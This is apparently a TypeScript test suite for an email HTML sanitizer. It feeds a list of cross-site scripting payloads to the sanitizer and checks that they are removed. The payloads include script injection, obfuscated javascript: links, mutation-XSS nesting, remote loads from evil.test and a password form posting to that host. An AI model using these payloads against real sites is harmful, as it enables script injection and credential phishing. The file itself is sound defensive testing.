import { describe, it } from "node:test";
import assert from "node:assert/strict";
import { cleanComposedHtml, cleanEmailHtml, emailDocument, htmlToText, plainTextToHtml, safeHref } from "./sanitize";
import { CARD_TAGS, LOGO, signatureCard } from "./signature-card";

const clean = (html: string) => cleanEmailHtml(html, { remote: () => ({ hold: "/held" }), inline: () => null });

describe("cleaning an email someone sent us", () => {
  const ATTACKS = [
    `<script>alert(1)</script>`,
    `<SCRIPT SRC=//evil.test/x.js></SCRIPT>`,
    `<scr<script>ipt>alert(1)</scr</script>ipt>`,
    `<img src=x onerror=alert(1)>`,
    `<img src="javascript:alert(1)">`,
    `<body onload=alert(1)>`,
    `<a href="javascript:alert(1)">x</a>`,
    `<a href="jav&#x09;ascript:alert(1)">x</a>`,
    `<a href="&#106;avascript:alert(1)">x</a>`,
    `<a href=" java\nscript:alert(1)">x</a>`,
    `<a href="data:text/html,<script>alert(1)</script>">x</a>`,
    `<a href="vbscript:msgbox(1)">x</a>`,
    `<iframe src="https://evil.test"></iframe>`,
    `<iframe srcdoc="<script>alert(1)</script>"></iframe>`,
    `<object data="evil.swf"></object><embed src="evil.swf">`,
    `<svg onload=alert(1)><script>alert(1)</script></svg>`,
    `<svg><a xlink:href="javascript:alert(1)"><text>x</text></a></svg>`,
    `<math><mtext><table><mglyph><style><img src=x onerror=alert(1)></style></mglyph></table></mtext></math>`,
    `<noscript><p title="</noscript><img src=x onerror=alert(1)>"></noscript>`,
    `<style>@import url(https://evil.test/x.css);</style>`,
    `<link rel=stylesheet href="https://evil.test/x.css">`,
    `<meta http-equiv="refresh" content="0;url=https://evil.test">`,
    `<base href="https://evil.test/">`,
    `<form action="https://evil.test"><input name=password><button>Go</button></form>`,
    `<div style="background:url(https://evil.test/t.gif)">x</div>`,
    `<div style="background-image:url('https://evil.test/t.gif')">x</div>`,
    `<div style="width:expression(alert(1))">x</div>`,
    `<div style="background:u\\72l(https://evil.test/t.gif)">x</div>`,
    `<div style="color:red;position:fixed;top:0;left:0;z-index:9999">x</div>`,
    `<video src="https://evil.test/v" autoplay onplay=alert(1)></video><audio src=x onerror=alert(1)>`,
    `<template><script>alert(1)</script></template>`,
    `<img src="data:image/svg+xml;base64,PHN2ZyBvbmxvYWQ9YWxlcnQoMSk+">`,
    `<p id="__next" class="adm">x</p>`,
  ];
  for (const attack of ATTACKS) {
    it(`leaves nothing dangerous in ${attack.slice(0, 60).replace(/\n/g, " ")}`, () => {
      const { html } = clean(attack);
      assert.doesNotMatch(html, /<\/?(?:script|iframe|object|embed|svg|math|style|link|meta|base|form|input|button|video|audio|template|body|noscript)\b/i);
      assert.doesNotMatch(html, /<[^>]+\son\w+\s*=/i);
      assert.doesNotMatch(html, /(?:javascript|vbscript):/i);
      assert.doesNotMatch(html, /url\s*\(|expression|position|evil\.test|svg\+xml/i);
      assert.doesNotMatch(html, /\s(?:id|class|srcdoc)=/i);
    });
  }

  it("keeps ordinary formatting", () => {
    const { html } = clean(`<table bgcolor="#fff"><tr><td style="color:#333;padding:4px"><b>Hi</b> <em>there</em></td></tr></table><ul><li>one</li></ul>`);
    assert.match(html, /<table bgcolor="#fff"><tr><td style="color:#333;padding:4px"><b>Hi<\/b> <em>there<\/em>/);
    assert.match(html, /<li>one<\/li>/);
  });

  it("blocks pictures from the web and counts them", () => {
    const r = cleanEmailHtml(`<img src="https://track.test/open.gif?id=1" width="1" height="1"><img src="//track.test/b.png">`, { remote: (u) => ({ hold: `/proxy?${new URL(u).hostname}` }), inline: () => null });
    assert.equal(r.remoteImages, 2);
    assert.doesNotMatch(r.html, /\ssrc=/);
    assert.match(r.html, /data-blocked="remote"/);
    assert.match(r.html, /data-src="\/proxy\?track\.test"/);
  });

  it("notes pictures sent inside the email, and can't be fooled by their names", () => {
    const r = clean(`<img src="cid:logo%40x"><img src='cid:"><script>alert(1)</script>'>`);
    assert.equal(r.cids[0], "logo@x");
    assert.doesNotMatch(r.html, /<script/);
  });

  it("opens links in a new tab, with where they go shown", () => {
    const { html } = clean(`<a href="https://evil-bank.example/login" target="_self" onclick="x()">https://mybank.co.uk</a>`);
    assert.equal(html, `<a href="https://evil-bank.example/login" title="https://evil-bank.example/login" target="_blank" rel="noopener noreferrer nofollow">https://mybank.co.uk</a>`);
  });

  it("puts a strict policy on the frame", () => {
    const doc = emailDocument("<p>x</p>");
    assert.match(doc, /default-src 'none'; img-src 'self' data:; style-src 'unsafe-inline'; form-action 'none'/);
    assert.doesNotMatch(doc, /script-src|<script/);
  });
});

describe("other text", () => {
  it("never treats plain text as HTML", () => {
    const html = plainTextToHtml(`<script>alert(1)</script> see https://example.org/a?b=1&c="x".`);
    assert.doesNotMatch(html, /<script/);
    assert.match(html, /&lt;script&gt;/);
    assert.match(html, /<a href="https:\/\/example\.org\/a\?b=1&amp;c="/);
  });
  it("allows only links people can follow", () => {
    assert.equal(safeHref("https://example.org/"), "https://example.org/");
    assert.equal(safeHref("mailto:a@b.co"), "mailto:a@b.co");
    for (const bad of ["javascript:alert(1)", "java\u0000script:alert(1)", "\u0001javascript:alert(1)", "file:///etc/passwd", "/admin", "", undefined]) assert.equal(safeHref(bad), null);
  });
  it("cleans what staff write to the same standard", () => {
    const html = cleanComposedHtml(`<p onclick="x()" style="color:red" class="a">Hi <b>there</b><img src=x onerror=alert(1)><script>alert(1)</script></p><a href="javascript:alert(1)">x</a>`);
    assert.equal(html, `<p>Hi <b>there</b></p><a>x</a>`);
  });
  it("lets the standard signature through, and only as we wrote it", () => {
    const card = signatureCard({ name: `Ann <b onclick="x()">& Co`, position: "Nurse", phone: "" }, "ann@thrivsphere.org");
    const clean = cleanComposedHtml(card);
    assert.ok(clean.includes(`src="${LOGO.src}"`) && clean.includes("Ann &lt;b onclick=") && clean.includes("11615975"));
    assert.equal(cleanComposedHtml(clean), clean);
    for (const part of Object.keys(CARD_TAGS)) assert.ok(clean.includes(`data-card="${part}"`), part);
    assert.ok(htmlToText(clean).startsWith(`Ann <b onclick="x()">& Co\nNurse\n07402 006863 · thrivsphere.org\nann@thrivsphere.org\n\nThriveSphere Wellbeing is a trading name`), htmlToText(clean));
    const own = signatureCard({ name: "Ann", position: "", phone: "+44 (0)7700 900123" }, "ann@thrivsphere.org");
    assert.ok(own.includes(`href="tel:+447700900123"`) && own.includes("+44 (0)7700 900123") && !own.includes("006863"));
    // Dressed up as the signature, but not it.
    const fake = cleanComposedHtml(`<div data-card="name" style="position:fixed;background:url(//evil.test)" onclick="x()">A</div><div data-card="card">B</div><table><tr><td>C</td></tr></table><img src="${LOGO.src}?who=1"><img src="${LOGO.src}" onerror="x()" style="width:9999px"><td data-card="__proto__">D</td>`);
    assert.ok(!/evil|onclick|onerror|fixed|9999|who=1|<table|__proto__/.test(fake), fake);
    assert.equal(fake.match(/<img/g)?.length, 1);
  });
  it("shows our own logo in an email without asking, and no other picture", () => {
    const seen = cleanEmailHtml(`<img src="${LOGO.src}"><img src="${LOGO.src}?id=7"><img src="https://evil.test/a.png">`, { remote: () => null, inline: () => null });
    assert.equal(seen.remoteImages, 2);
    assert.equal(seen.html.match(/ src="/g)?.length, 1);
  });
  it("makes readable plain text", () => {
    assert.equal(htmlToText(`<p>Hi &amp; welcome</p><ul><li>one</li><li>two</li></ul><p>See <a href="https://example.org">our site</a> &lt;now&gt;</p>`), "Hi & welcome\n\n- one\n- two\nSee our site (https://example.org) <now>");
  });
});
